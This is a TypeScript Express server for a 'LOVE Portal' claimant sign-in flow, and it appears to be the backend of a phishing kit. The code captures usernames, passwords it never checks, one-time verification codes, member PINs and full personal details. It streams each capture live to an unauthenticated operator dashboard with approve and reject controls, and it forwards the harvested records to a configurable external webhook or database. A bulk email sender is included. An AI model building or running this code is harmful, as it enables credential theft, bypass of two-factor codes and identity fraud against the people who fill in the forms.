import 'dotenv/config';
import express from 'express';
import http from 'node:http';
import path from 'node:path';
import type { Request, Response } from 'express';
import {
  addNewsletterSubscribers,
  createClaimantSession,
  createVisitorAlert,
  deleteNewsletterSubscriber,
  deleteSessionById,
  getAdminDashboardData,
  getAdminSettings,
  getPortalConfig,
  getSessionById,
  listNewsletterCampaigns,
  listNewsletterSubscribers,
  markAllRecordsExternalSynced,
  markSessionExternalSync,
  markVerificationLogExternalSync,
  recordNewsletterCampaign,
  regenerateVerificationCode,
  registerAccount,
  saveAdminSettings,
  savePortalConfig,
  setAdminDecision,
  submitBioData,
  submitMemberPin,
  submitVerificationCode,
  unsubscribeSubscriberByToken,
  updateNewsletterSubscriberStatus,
  updateSessionStep2,
} from './server/db.ts';
import type {
  BioDataPayload,
  ClaimantSessionRecord,
  SignInMethod,
  SubscriberStatus,
} from './src/types/portal.ts';
import {
  buildResendEmailPayload,
  escapeHtml,
  inferContactMethod,
  parseSubscriberBulkInput,
} from './src/utils/portalLogic.ts';

const app = express();
const PORT =
  process.env.NODE_ENV === 'production'
    ? Number(process.env.PORT || 3000)
    : 3000;

app.set('trust proxy', true);
app.use(express.json({ limit: '1mb' }));

// Optional explicit Cloudflare Pages origin allowance when frontend & backend are split
const allowedCloudflareOrigin = (process.env.CLOUDFLARE_PAGES_ORIGIN || '').trim().replace(/\/+$/, '');
if (allowedCloudflareOrigin) {
  app.use('/api', (req, res, next) => {
    const reqOrigin = req.headers.origin;
    if (reqOrigin && reqOrigin === allowedCloudflareOrigin) {
      res.setHeader('Access-Control-Allow-Origin', allowedCloudflareOrigin);
      res.setHeader('Vary', 'Origin');
      res.setHeader('Access-Control-Allow-Methods', 'GET,POST,PATCH,DELETE,OPTIONS');
      res.setHeader('Access-Control-Allow-Headers', 'Content-Type,Authorization');
      if (req.method === 'OPTIONS') {
        res.status(204).end();
        return;
      }
    }
    next();
  });
}

// Connected Admin SSE Clients
const sseClients = new Set<Response>();

function broadcastEvent(event: string, payload: unknown): void {
  const serialized = `event: ${event}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const res of sseClients) {
    try {
      res.write(serialized);
    } catch {
      sseClients.delete(res);
    }
  }
}

function extractClientIp(req: Request): string {
  const forwarded = req.headers['x-forwarded-for'];
  if (typeof forwarded === 'string' && forwarded.length > 0) {
    return forwarded.split(',')[0].trim();
  }
  return req.ip || req.socket.remoteAddress || '127.0.0.1';
}

function flattenSessionForExternalDb(session: ClaimantSessionRecord): Record<string, unknown> {
  const bio = session.bioData;
  return {
    session_id: session.id,
    status: session.status,
    sign_in_method: session.method,
    username: session.username || (session.method === 'username' ? session.contact : ''),
    username_or_email: session.contact,
    remember_me: session.rememberMe,
    password_entered: session.passwordEntered,
    last_pin: session.lastPin || session.verificationCode,
    verification_code: session.verificationCode,
    expected_code: session.expectedCode,
    all_logged_codes: (session.verificationLogs ?? []).map((l) => l.codeEntered).join(' | '),
    first_name: bio?.firstName ?? '',
    last_name: bio?.lastName ?? '',
    date_of_birth: bio?.dateOfBirth ?? '',
    claimant_ref_id: bio?.claimantRefId ?? '',
    bio_email: bio?.email ?? '',
    bio_phone: bio?.phone ?? '',
    street_address: bio?.streetAddress ?? '',
    city: bio?.city ?? '',
    state_region: bio?.stateRegion ?? '',
    postal_code: bio?.postalCode ?? '',
    occupation: bio?.occupation ?? '',
    emergency_contact_name: bio?.emergencyContactName ?? '',
    emergency_contact_phone: bio?.emergencyContactPhone ?? '',
    ip_address: session.ipAddress,
    created_at: session.createdAt,
    updated_at: session.updatedAt,
  };
}

async function dispatchExternalWebhook(payload: Record<string, unknown>): Promise<boolean> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return false;
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 4500);

    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (settings.externalDbApiKey) {
      headers.Authorization = `Bearer ${settings.externalDbApiKey}`;
      headers.apikey = settings.externalDbApiKey;
    }

    const session = payload.session as ClaimantSessionRecord | undefined;
    const isSupabaseRest = settings.webhookUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload =
      isSupabaseRest && session
        ? flattenSessionForExternalDb(session)
        : {
            source: 'LOVE Portal',
            alertEmail: settings.alertEmail,
            ...(session ? { flatRecord: flattenSessionForExternalDb(session) } : {}),
            ...payload,
          };

    const resp = await fetch(settings.webhookUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
      signal: controller.signal,
    });
    clearTimeout(timeout);
    return resp.ok;
  } catch {
    return false;
  }
}

async function syncSessionWithExternalDb(
  eventType: string,
  session: ClaimantSessionRecord,
  extra: Record<string, unknown> = {}
): Promise<void> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return;
  const ok = await dispatchExternalWebhook({ type: eventType, session, ...extra });
  const updated = markSessionExternalSync(session.id, ok ? 'synced' : 'failed');
  if (typeof extra.logId === 'string') {
    markVerificationLogExternalSync(extra.logId, ok ? 'synced' : 'failed');
  }
  if (updated) {
    broadcastEvent('session_updated', updated);
  }
}

// ============================================================================
// API ROUTES
// ============================================================================

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, service: 'LOVE Portal' });
});

app.get('/api/portal/config', (_req, res) => {
  res.json({ portalConfig: getPortalConfig() });
});

// Visitor access alert endpoint
app.post('/api/visitors/alert', async (req, res) => {
  const { eventType = 'page_visit', contact = '', method = '', codeEntered = '', detail = '' } = req.body ?? {};
  const allowedEvents = new Set([
    'page_visit',
    'signin_attempt',
    'password_submitted',
    'code_submitted',
    'bio_submitted',
    'account_registered',
  ]);
  const safeEvent = allowedEvents.has(eventType) ? eventType : 'page_visit';
  const alert = createVisitorAlert({
    eventType: safeEvent,
    contact: String(contact).slice(0, 160),
    method: String(method).slice(0, 32),
    codeEntered: String(codeEntered).slice(0, 32),
    detail: String(detail).slice(0, 240),
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'visitor_alert', alert });

  res.status(201).json({ alert });
});

// Step 1: Username or Email sign-in initiation
app.post('/api/auth/step1', (req, res) => {
  const contact = String(req.body?.contact ?? '').trim().slice(0, 160);
  const rawMethod = req.body?.method;
  const method: SignInMethod =
    rawMethod === 'mobile' || rawMethod === 'username' || rawMethod === 'email'
      ? rawMethod
      : inferContactMethod(contact);
  const rememberMe = Boolean(req.body?.rememberMe);

  if (!contact) {
    res.status(400).json({ error: 'Username or email is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const session = createClaimantSession({
    method,
    contact,
    username: method === 'username' ? contact : String(req.body?.username ?? '').trim().slice(0, 80),
    rememberMe,
    ipAddress,
    userAgent,
  });

  const alert = createVisitorAlert({
    eventType: 'signin_attempt',
    contact,
    method,
    detail: `${method === 'username' ? 'Username' : method === 'mobile' ? 'Phone' : 'Email'} submitted: ${contact}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_created', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('signin_attempt', session, { alert });

  res.status(201).json({ session });
});

// Step 2: Password verification
app.post('/api/auth/step2', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const password = String(req.body?.password ?? '');

  if (!sessionId || !password) {
    res.status(400).json({ error: 'Session ID and password are required.' });
    return;
  }

  const session = updateSessionStep2(sessionId, password);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const alert = createVisitorAlert({
    eventType: 'password_submitted',
    contact: session.contact,
    method: session.method,
    detail: `Credential verified for ${session.contact}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('password_submitted', session, { alert });

  res.json({ session });
});

// Resend verification code
app.post('/api/auth/resend-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const session = regenerateVerificationCode(sessionId);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  broadcastEvent('session_updated', session);
  res.json({ session });
});

// Step 3: Verification code / Last PIN submission before redirecting to Welcome Claimants / Bio Data
app.post('/api/auth/verify-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const code = String(req.body?.code ?? '').trim().slice(0, 16);

  if (!sessionId || !code) {
    res.status(400).json({ error: 'Verification code is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitVerificationCode(sessionId, code, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const channelLabel =
    session.method === 'mobile'
      ? 'Phone / SMS Code'
      : session.method === 'username'
      ? 'Account / PIN Code'
      : 'Email / PIN Code';

  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: code,
    detail: `${channelLabel}: ${code}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('code_submitted', session, { alert, verificationLog: log, logId: log.id });

  res.json({ session, verificationLog: log });
});

// Service Provider Member Confirmation & 4-Digit PIN persistence
app.post('/api/auth/member-pin', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const pin = String(req.body?.pin ?? '').trim().slice(0, 16);
  const confirmChoice = String(req.body?.confirmChoice ?? 'correct').trim().slice(0, 32);

  if (!sessionId || !pin) {
    res.status(400).json({ error: 'Session ID and PIN are required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitMemberPin(sessionId, pin, confirmChoice, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: pin,
    detail: `Member PIN (${confirmChoice}): ${pin}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('member_pin_submitted', session, {
    alert,
    verificationLog: log,
    logId: log.id,
  });

  res.json({ session, verificationLog: log });
});

// Poll/fetch claimant session state (used by Welcome Claimants pending page)
app.get('/api/auth/session/:id', (req, res) => {
  const session = getSessionById(req.params.id);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  res.json({
    id: session.id,
    status: session.status,
    method: session.method,
    contact: session.contact,
    expectedCode: session.expectedCode,
    adminNote: session.adminNote,
    updatedAt: session.updatedAt,
  });
});

// Step 6: Approved or member-verified claimant Bio Data submission
app.post('/api/auth/bio-data', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const bioData = req.body?.bioData as BioDataPayload | undefined;
  const memberVerified = Boolean(req.body?.memberVerified);

  if (!sessionId || !bioData) {
    res.status(400).json({ error: 'Session ID and bio data are required.' });
    return;
  }

  const existing = getSessionById(sessionId);
  if (!existing) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  if (!memberVerified && existing.status !== 'approved' && existing.status !== 'bio_completed') {
    res.status(403).json({ error: 'Session has not been approved by an administrator yet.' });
    return;
  }

  const updated = submitBioData(sessionId, bioData);
  const alert = createVisitorAlert({
    eventType: 'bio_submitted',
    contact: existing.contact,
    method: existing.method,
    codeEntered: existing.lastPin || existing.verificationCode,
    detail: `Bio Data submitted for ${bioData.firstName} ${bioData.lastName} (${bioData.claimantRefId})`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  if (updated) {
    broadcastEvent('session_updated', updated);
    void syncSessionWithExternalDb('bio_submitted', updated, { alert });
  }
  broadcastEvent('visitor_alert', alert);

  res.json({ session: updated });
});

// Create account registration
app.post('/api/auth/register', (req, res) => {
  const fullName = String(req.body?.fullName ?? '').trim().slice(0, 120);
  const username = String(req.body?.username ?? '').trim().slice(0, 80);
  const email = String(req.body?.email ?? '').trim().slice(0, 160);

  if (!fullName || !email.includes('@')) {
    res.status(400).json({ error: 'Valid full name and email are required.' });
    return;
  }

  const account = registerAccount(fullName, email, username);
  const alert = createVisitorAlert({
    eventType: 'account_registered',
    contact: account.username ? `${account.username} (${account.email})` : account.email,
    method: account.username ? 'username' : 'email',
    detail: `Registered account for ${account.fullName}${account.username ? ` · Username: ${account.username}` : ''}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('account_registered', account);
  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'account_registered', account, alert });

  res.status(201).json({ account });
});

// Admin SSE Live Stream
app.get('/api/admin/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders?.();

  sseClients.add(res);
  res.write(`event: connected\ndata: ${JSON.stringify({ ok: true })}\n\n`);

  const keepAlive = setInterval(() => {
    try {
      res.write(': keepalive\n\n');
    } catch {
      clearInterval(keepAlive);
      sseClients.delete(res);
    }
  }, 25000);

  req.on('close', () => {
    clearInterval(keepAlive);
    sseClients.delete(res);
  });
});

// Admin Dashboard full state
app.get('/api/admin/dashboard', (_req, res) => {
  res.json(getAdminDashboardData());
});

// Admin approve/reject decision
app.post('/api/admin/sessions/:id/decision', (req, res) => {
  const decision = req.body?.decision;
  const adminNote = String(req.body?.adminNote ?? '').slice(0, 300);

  if (decision !== 'approved' && decision !== 'rejected') {
    res.status(400).json({ error: 'Decision must be "approved" or "rejected".' });
    return;
  }

  const updated = setAdminDecision(req.params.id, decision, adminNote);
  if (!updated) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }

  broadcastEvent('session_updated', updated);
  void syncSessionWithExternalDb(`admin_${decision}`, updated);

  res.json({ session: updated });
});

// Delete session
app.delete('/api/admin/sessions/:id', (req, res) => {
  const deleted = deleteSessionById(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }
  broadcastEvent('session_deleted', { id: req.params.id });
  res.json({ ok: true });
});

// Save admin notification settings
app.post('/api/admin/settings', (req, res) => {
  const updated = saveAdminSettings(req.body ?? {});
  res.json({ settings: updated });
});

// Save public main page configuration
app.post('/api/admin/portal-config', (req, res) => {
  const updated = savePortalConfig(req.body ?? {});
  broadcastEvent('portal_config_updated', updated);
  res.json({ portalConfig: updated });
});

// Cloud sync endpoint (pushes database export to configured external URL e.g. Supabase/Neon/Webhook)
app.post('/api/admin/cloud-sync', async (req, res) => {
  const settings = getAdminSettings();
  const targetUrl = String(req.body?.webhookUrl || settings.webhookUrl || '').trim();
  const apiKey = String(req.body?.externalDbApiKey ?? settings.externalDbApiKey ?? '').trim();
  const payload = getAdminDashboardData();

  if (!targetUrl) {
    res.json({
      synced: false,
      mode: 'snapshot_ready',
      message: 'No external webhook/cloud URL configured. Cloud snapshot JSON is ready for download.',
      snapshot: payload,
    });
    return;
  }

  try {
    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (apiKey) {
      headers.Authorization = `Bearer ${apiKey}`;
      headers.apikey = apiKey;
    }

    const isSupabaseRest = targetUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload = isSupabaseRest
      ? payload.sessions.map(flattenSessionForExternalDb)
      : {
          exportedAt: new Date().toISOString(),
          source: 'LOVE Portal Admin Database',
          records: payload.sessions,
          flatRecords: payload.sessions.map(flattenSessionForExternalDb),
          verificationLogs: payload.verificationLogs,
          alerts: payload.alerts,
        };

    const resp = await fetch(targetUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
    });

    if (!resp.ok) {
      res.status(502).json({
        synced: false,
        message: `External database endpoint returned HTTP ${resp.status}.`,
      });
      return;
    }

    markAllRecordsExternalSynced();
    const refreshed = getAdminDashboardData();

    res.json({
      synced: true,
      mode: 'remote_pushed',
      sessions: refreshed.sessions,
      verificationLogs: refreshed.verificationLogs,
      message: `Synced ${payload.sessions.length} claimant records and ${payload.verificationLogs.length} verification logs to external database.`,
    });
  } catch (err) {
    res.status(502).json({
      synced: false,
      message: err instanceof Error ? err.message : 'Failed to reach external database endpoint.',
    });
  }
});

// ============================================================================
// RESEND OPT-IN NEWSLETTER & CAMPAIGNS ROUTES
// ============================================================================

function getBaseAppUrl(req: Request): string {
  const configured = (process.env.APP_URL || '').trim().replace(/\/+$/, '');
  if (configured && /^https?:\/\//i.test(configured)) {
    return configured;
  }
  const proto = req.protocol || 'https';
  const host = req.get('host') || `localhost:${PORT}`;
  return `${proto}://${host}`;
}

app.get('/api/admin/newsletter', (_req, res) => {
  res.json({
    subscribers: listNewsletterSubscribers(),
    campaigns: listNewsletterCampaigns(),
    resendConfigured: Boolean(process.env.RESEND_API_KEY && process.env.RESEND_API_KEY.trim()),
    defaultFromEmail: (process.env.RESEND_DEFAULT_FROM || '').trim(),
  });
});

app.post('/api/admin/newsletter/subscribers', (req, res) => {
  const rawBulk = String(req.body?.bulkText ?? '').trim();
  const singleEmail = String(req.body?.email ?? '').trim();
  const singleName = String(req.body?.name ?? '').trim();
  const consentSource = String(req.body?.consentSource ?? 'Admin Opt-In Import').trim();

  const entries: Array<{ email: string; name: string }> = [];
  const invalid: string[] = [];

  if (rawBulk) {
    const parsed = parseSubscriberBulkInput(rawBulk);
    entries.push(...parsed.valid);
    invalid.push(...parsed.invalid);
  } else if (singleEmail) {
    const parsed = parseSubscriberBulkInput(
      singleName ? `${singleName} <${singleEmail}>` : singleEmail
    );
    entries.push(...parsed.valid);
    invalid.push(...parsed.invalid);
  }

  if (entries.length === 0) {
    res.status(400).json({
      error:
        invalid.length > 0
          ? `No valid email addresses found (${invalid[0]}).`
          : 'Please enter at least one valid email address.',
    });
    return;
  }

  const result = addNewsletterSubscribers(entries, consentSource);
  broadcastEvent('newsletter_updated', { subscribers: result.subscribers });

  res.status(201).json({
    added: result.added,
    skipped: result.skipped,
    invalidCount: invalid.length,
    subscribers: result.subscribers,
  });
});

app.patch('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const status = req.body?.status;
  const allowed: SubscriberStatus[] = ['subscribed', 'unsubscribed', 'bounced'];
  if (!allowed.includes(status)) {
    res.status(400).json({ error: 'Invalid subscriber status.' });
    return;
  }

  const updated = updateNewsletterSubscriberStatus(req.params.id, status);
  if (!updated) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }

  const subscribers = listNewsletterSubscribers();
  broadcastEvent('newsletter_updated', { subscribers });
  res.json({ subscriber: updated, subscribers });
});

app.delete('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const deleted = deleteNewsletterSubscriber(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }
  const subscribers = listNewsletterSubscribers();
  broadcastEvent('newsletter_updated', { subscribers });
  res.json({ ok: true, subscribers });
});

app.post('/api/admin/newsletter/send', async (req, res) => {
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  if (!resendApiKey) {
    res.status(400).json({
      error:
        'RESEND_API_KEY is not configured in server Secrets. Add your Resend API key in environment secrets to send campaigns.',
    });
    return;
  }

  const mode = req.body?.mode === 'test' ? 'test' : 'broadcast';
  const fromName = String(req.body?.fromName ?? 'LOVE Updates').trim().slice(0, 120);
  const fromEmail = String(req.body?.fromEmail ?? '').trim().slice(0, 160);
  const replyTo = String(req.body?.replyTo ?? '').trim().slice(0, 160);
  const subject = String(req.body?.subject ?? '').trim().slice(0, 200);
  const previewText = String(req.body?.previewText ?? '').trim().slice(0, 200);
  const bodyText = String(req.body?.bodyText ?? '').trim().slice(0, 20000);
  const physicalAddress = String(req.body?.physicalAddress ?? '').trim().slice(0, 300);
  const testEmail = String(req.body?.testEmail ?? '').trim().toLowerCase().slice(0, 160);

  const emailPattern = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  if (!emailPattern.test(fromEmail)) {
    res.status(400).json({ error: 'Please provide a valid custom domain From email address.' });
    return;
  }
  if (replyTo && !emailPattern.test(replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!subject || !bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const baseUrl = getBaseAppUrl(req);
  const recipients =
    mode === 'test'
      ? [{ email: testEmail, name: 'Test Recipient', unsubscribeToken: 'test-preview' }]
      : listNewsletterSubscribers().filter((s) => s.status === 'subscribed');

  if (mode === 'test' && !emailPattern.test(testEmail)) {
    res.status(400).json({ error: 'Please enter a valid test email address.' });
    return;
  }

  if (recipients.length === 0) {
    res.status(400).json({ error: 'No active subscribed contacts found. Add subscribers first.' });
    return;
  }

  const payloads = recipients.map((r) =>
    buildResendEmailPayload({
      fromName,
      fromEmail,
      replyTo,
      toEmail: r.email,
      recipientName: r.name,
      subject: mode === 'test' ? `[TEST] ${subject}` : subject,
      previewText,
      bodyText,
      physicalAddress,
      unsubscribeUrl: `${baseUrl}/api/newsletter/unsubscribe?token=${encodeURIComponent(r.unsubscribeToken)}`,
    })
  );

  let sentCount = 0;
  let failedCount = 0;
  const errors: string[] = [];

  // Send via Resend single or /emails/batch (up to 100 per batch)
  try {
    if (payloads.length === 1) {
      const resp = await fetch('https://api.resend.com/emails', {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${resendApiKey}`,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(payloads[0]),
      });
      if (resp.ok) {
        sentCount = 1;
      } else {
        failedCount = 1;
        const errBody = await resp.text();
        errors.push(`Resend HTTP ${resp.status}: ${errBody.slice(0, 180)}`);
      }
    } else {
      for (let i = 0; i < payloads.length; i += 100) {
        const chunk = payloads.slice(i, i + 100);
        const resp = await fetch('https://api.resend.com/emails/batch', {
          method: 'POST',
          headers: {
            Authorization: `Bearer ${resendApiKey}`,
            'Content-Type': 'application/json',
          },
          body: JSON.stringify(chunk),
        });
        if (resp.ok) {
          sentCount += chunk.length;
        } else {
          failedCount += chunk.length;
          const errBody = await resp.text();
          errors.push(`Resend batch HTTP ${resp.status}: ${errBody.slice(0, 180)}`);
        }
      }
    }
  } catch (err) {
    failedCount = recipients.length - sentCount;
    errors.push(err instanceof Error ? err.message : 'Network error contacting Resend.');
  }

  const campaignStatus =
    failedCount === 0 ? 'sent' : sentCount > 0 ? 'partial' : 'failed';

  const campaign =
    mode === 'test'
      ? null
      : recordNewsletterCampaign({
          fromName,
          fromEmail,
          replyTo,
          subject,
          previewText,
          bodyText,
          physicalAddress,
          recipientCount: recipients.length,
          sentCount,
          failedCount,
          status: campaignStatus,
          errorSummary: errors.join('; ').slice(0, 300),
        });

  if (campaign) {
    broadcastEvent('newsletter_updated', {
      campaigns: listNewsletterCampaigns(),
    });
  }

  if (sentCount === 0) {
    res.status(502).json({
      error: errors[0] || 'Resend rejected the campaign request. Verify your sending domain in Resend.',
      campaign,
    });
    return;
  }

  res.json({
    sentCount,
    failedCount,
    campaign,
    message:
      mode === 'test'
        ? `Sent test email to ${testEmail} via Resend.`
        : `Campaign sent via Resend: ${sentCount} delivered, ${failedCount} failed.`,
  });
});

// RFC-8058 One-Click Unsubscribe (POST for Gmail/mail clients, GET for human browser clicks)
app.post('/api/newsletter/unsubscribe', (req, res) => {
  const token = String(req.query.token ?? req.body?.token ?? '').trim();
  if (token === 'test-preview') {
    res.status(200).json({ ok: true, message: 'Test unsubscribe verified.' });
    return;
  }
  const updated = unsubscribeSubscriberByToken(token);
  if (!updated) {
    res.status(404).json({ error: 'Unsubscribe link not found or expired.' });
    return;
  }
  broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });
  res.status(200).json({ ok: true, email: updated.email });
});

app.get('/api/newsletter/unsubscribe', (req, res) => {
  const token = String(req.query.token ?? '').trim();
  if (token === 'test-preview') {
    res
      .status(200)
      .type('html')
      .send(
        '<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;"><h2>Test Unsubscribe Preview</h2><p>One-click unsubscribe links work automatically for live subscribers.</p></body></html>'
      );
    return;
  }
  const updated = unsubscribeSubscriberByToken(token);
  if (!updated) {
    res
      .status(404)
      .type('html')
      .send(
        '<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;"><h2>Invalid Unsubscribe Link</h2><p>This unsubscribe link is invalid or has already been removed.</p></body></html>'
      );
    return;
  }
  broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });
  res
    .status(200)
    .type('html')
    .send(
      `<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;color:#1e293b;"><h2>You Have Been Unsubscribed</h2><p><strong>${escapeHtml(
        updated.email
      )}</strong> will no longer receive promotional newsletters.</p></body></html>`
    );
});

// ============================================================================
// VITE / STATIC SPA SERVING
// ============================================================================

async function startServer() {
  const httpServer = http.createServer(app);

  if (process.env.NODE_ENV !== 'production') {
    const { createServer } = await import('vite');
    const vite = await createServer({
      server: {
        middlewareMode: true,
        hmr: false,
        ws: false,
      },
      appType: 'spa',
    });

    app.get('/@vite/client', async (_req, res, next) => {
      try {
        const transformed = await vite.transformRequest('/@vite/client');
        if (!transformed) {
          next();
          return;
        }
        const safeCode = transformed.code.replace(
          'transport.connect(createHMRHandler(handleMessage));',
          '/* HMR WebSocket disabled */'
        );
        res.setHeader('Content-Type', 'application/javascript');
        res.send(safeCode);
      } catch {
        next();
      }
    });

    app.use(vite.middlewares);
  } else {
    const distDir = path.resolve(process.cwd(), 'dist');
    app.use(express.static(distDir));
    app.get('*', (_req, res) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  httpServer.listen(PORT, '0.0.0.0', () => {
    console.log(`LOVE Portal server listening on http://localhost:${PORT}`);
  });
}

startServer();
